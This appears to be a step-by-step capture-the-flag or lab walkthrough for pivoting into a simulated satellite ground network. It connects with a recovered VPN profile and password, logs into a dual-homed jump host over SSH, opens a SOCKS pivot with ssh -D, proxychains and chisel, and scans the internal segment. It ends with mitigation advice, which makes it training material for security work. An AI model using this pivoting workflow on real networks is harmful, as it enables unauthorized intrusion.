# 02: VPN Pivot & Jump Host

> **Position:** you hold `groundnet-access.ovpn` and `ops_svc` / `Apogee#2027!`, both from guide
> 01. Goal: get onto `groundnet`, SSH the jump host, and turn it into your route into `satnet`.
> Every step below is written assuming you've never done this exact pivot before — each one
> says what you should see, and what to do if you see something else.

## Objective

Bring up the OpenVPN tunnel, locate and log into the dual-homed `jump-host`, and open a SOCKS
pivot so your Kali tools can reach the `satnet` segment where the fleet lives.

---

## Background

The VPN profile drops you onto `groundnet` (172.28.1.0/24). Nothing on the satellite network is
reachable from there directly — but the `jump-host` has a second NIC on `satnet`. That is the
textbook pivot box: own it, and its second leg becomes your road in.

A heads-up before you start: three of the steps below (the VPN connect, the SOCKS pivot, and
the host-key prompt) either print almost nothing or ask you a yes/no question you might not be
expecting. None of that means something's broken — it's exactly why each one has an explicit
"what you should see" and a "how to tell it actually worked" check.

---

## Steps

### 1. Bring up the tunnel — with a log you can actually read

`openvpn ... --daemon` on its own writes its connection log nowhere you can see — if the
handshake fails, you'd have zero information. Always give it an explicit `--log` file:

```bash
openvpn --config groundnet-access.ovpn --daemon --log ovpn-client.log
sleep 3
grep -E "Initialization Sequence Completed|AUTH_FAILED|TLS Error" ovpn-client.log
```

You want to see exactly this line (nothing else matters as much):

```
2026-12-01 21:29:18 Initialization Sequence Completed
```

That line — not just a `tun0` interface existing — is the real proof the tunnel is up: OpenVPN
creates the `tun0` device early, before the handshake even finishes, so `ip addr show tun0`
alone can look fine while the tunnel itself never actually came up. If you see `AUTH_FAILED` or
`TLS Error` instead, your `.ovpn` file is wrong or stale — re-pull it from guide 01's step 6 and
try again (`pkill openvpn` first so the old attempt isn't still holding the interface).

Confirm it for real by reaching something on the other side of the tunnel:

```bash
ip addr show tun0 | grep inet          # your tunnel IP, 10.8.0.x/24
ping -c2 172.28.1.10                   # the jump host, across the tunnel
```
```
inet 10.8.0.2/24 brd 10.8.0.255 scope global tun0
64 bytes from 172.28.1.10: icmp_seq=1 ttl=63 time=0.26 ms
```

If that `ping` times out even though `Initialization Sequence Completed` printed, something
else is blocking the route — re-check `ovpn-client.log` for a `PUSH_REPLY` line mentioning
`route 172.28.1.0` (it should be there; if it isn't, the server-side push failed and this is
worth reporting, not something you did wrong).

### 2. Find the jump host

```bash
nmap -sn 172.28.1.0/24
```
```
Nmap scan report for 172.28.1.1
Nmap scan report for 172.28.1.10
Nmap scan report for 172.28.1.254
Nmap done: 256 IP addresses (3 hosts up) scanned in ...
```

Three hosts, not one — don't let that throw you. `.1` is the VPN gateway's own inside leg,
`.254` is the network's own router/gateway address, and `.10` is the one actual target. Narrow
it down by what's actually running something interesting:

```bash
nmap -Pn -p 22 172.28.1.1-20
```
```
Nmap scan report for 172.28.1.10
PORT   STATE SERVICE
22/tcp open  ssh
```

`172.28.1.10` is the jump host — the only host on `groundnet` running SSH.

### 3. SSH in

```bash
ssh ops_svc@172.28.1.10
```

**The very first time**, before it even asks for a password, you'll see this:

```
The authenticity of host '172.28.1.10 (172.28.1.10)' can't be established.
ED25519 key fingerprint is SHA256:...
Are you sure you want to continue connecting (yes/no/[fingerprint])?
```

This is completely normal — SSH has never talked to this host before and is asking you to
trust its key. Type `yes` and press enter. *Then* it asks for the password:

```
ops_svc@172.28.1.10's password:
```

Type `Apogee#2027!` (it won't echo anything to the screen — that's normal too) and press enter.
You land on a shell prompt on the pivot box. Confirm its second leg:

```bash
ip -4 addr | grep inet
```
```
inet 172.28.1.10/24 ...      # groundnet
inet 172.28.2.5/24  ...      # satnet  ← the way in
```

Two addresses on two different subnets — that second one is why this box matters.

### 4. Open a SOCKS pivot into satnet

Log back out to your Kali shell (`exit` or a new terminal) for this step. SSH's `-D` flag turns
the connection itself into a SOCKS5 proxy — the cleanest pivot, no files uploaded anywhere.

```bash
ssh -f -N -D 1080 ops_svc@172.28.1.10
```

You'll get the password prompt again (same as step 3 — type `Apogee#2027!`), and then —
**this is the part that looks broken but isn't** — the command prints nothing at all and just
returns you to your prompt. `-f` backgrounds it and `-N` means "don't run a remote command," so
silence is the correct, successful outcome. Verify it's actually there instead of trusting the
silence:

```bash
ss -ltnp | grep 1080
```
```
LISTEN 0 128 127.0.0.1:1080 0.0.0.0:* users:(("ssh",pid=...))
```

If that line isn't there, the `ssh -D` command above didn't actually start (wrong password,
typo in the IP) — rerun it and watch for an error this time instead of assuming silence means
success.

Now point `proxychains4` at it. **This step has one easy-to-miss gotcha**: Kali's
`/etc/proxychains4.conf` ships with `strict_chain` active and a leftover default entry
(`socks4 127.0.0.1 9050`, meant for Tor) still in the proxy list. `strict_chain` requires
*every* proxy in that list to work, in order — so if you just append your own entry underneath
that dead Tor line, every proxied command will fail (silently, no obvious error) because the
chain never gets past the first, non-existent hop. Disable that line, don't just add to it:

```bash
sed -i 's/^socks4.*9050/#&/' /etc/proxychains4.conf
grep -q 'socks5 127.0.0.1 1080' /etc/proxychains4.conf || \
  echo 'socks5 127.0.0.1 1080' >> /etc/proxychains4.conf
tail -4 /etc/proxychains4.conf
```
```
# defaults set to "tor"
#socks4 	127.0.0.1 9050

socks5 127.0.0.1 1080
```

Sanity-check the pivot itself before trying anything bigger — one plain request through it:

```bash
proxychains4 -q curl -s -o /dev/null -w 'HTTP %{http_code}\n' http://172.28.2.30:8080/
```
```
HTTP 200
```

If that prints `HTTP 000` instead, the Tor entry above wasn't actually disabled (check
`grep 9050 /etc/proxychains4.conf` — it must show a `#` in front) or the SOCKS listener from
the `ss -ltnp` check above isn't actually running.

> Prefer `chisel` instead of SSH `-D`? `scp chisel ops_svc@172.28.1.10:/tmp/`, run a reverse
> SOCKS back to a `chisel server --reverse` on Kali. Either way you end up with the same kind
> of SOCKS proxy onto `satnet`. Note raw-socket spoofing (Act III) is **not** proxyable through
> either method — that step runs from a satnet host directly.

### 5. Map satnet through the pivot

Scan the *specific* hosts you already have reason to care about, not the whole `/24` — every
address nmap probes through this pivot is a full SOCKS round-trip over SSH, and a blind sweep of
all 256 addresses can sit for several minutes with no output, which feels exactly like a hang
even though it's just slow:

```bash
proxychains4 -q nmap -Pn -sT -p 7000,7001,8088,8099,9001,8080 \
  172.28.2.5,10,11,12,20,30
```
```
172.28.2.5   (jump-host itself)               — all 6 probed ports closed
172.28.2.10  (sat-alpha)                      — all 6 probed ports closed (it's UDP-only, see below)
172.28.2.11  8099/tcp open  (contact-scheduler)
172.28.2.12  (ephemeris-feed)                 — all 6 probed ports closed (also UDP-only)
172.28.2.20  8088/tcp open  (ground-relay API)
172.28.2.30  8080/tcp open  (fleet-ops dashboard)
```

`sat-alpha` and `ephemeris-feed` correctly show nothing open on a **TCP** scan — their only
real services are UDP (the satellite's TM downlink and TC uplink on 7000/7001, and the
ephemeris feed's own UDP traffic). You'll reach those with the CCSDS tooling in the next guide,
not with nmap. You now see the fleet's ground segment. `sat-bravo` and `sat-charlie` are nowhere
on `satnet` at all — reaching them is Act II's payoff, a few guides from now.

---

## Vulnerability

- Credentials and a live VPN profile recovered in Act I grant real network access.
- Password SSH auth on a dual-homed pivot with no MFA and no network segmentation between the
  VPN user and the internal pivot.
- A single host bridging the operator network and the satellite network with no host-based
  firewalling.

## Mitigation

| Control | Fix |
|---|---|
| MFA on remote access | Certificate + second factor for VPN and SSH; no reusable passwords |
| Pivot hardening | No general-purpose dual-homed jump boxes; bastions with session recording and allow-lists |
| Segmentation | The operator VPN should not terminate adjacent to the satellite control plane |

## Real-World Parallel

Flat ground-segment networks where one compromised operator workstation or VPN endpoint reaches
mission-control systems is a recurring finding in space-sector assessments and the mechanism
behind several SATCOM intrusions.

## Next Step

→ [03_satellite_alpha_recon_and_injection.md](03_satellite_alpha_recon_and_injection.md): sniff
`sat-alpha`'s plaintext telemetry and inject unauthenticated telecommands.
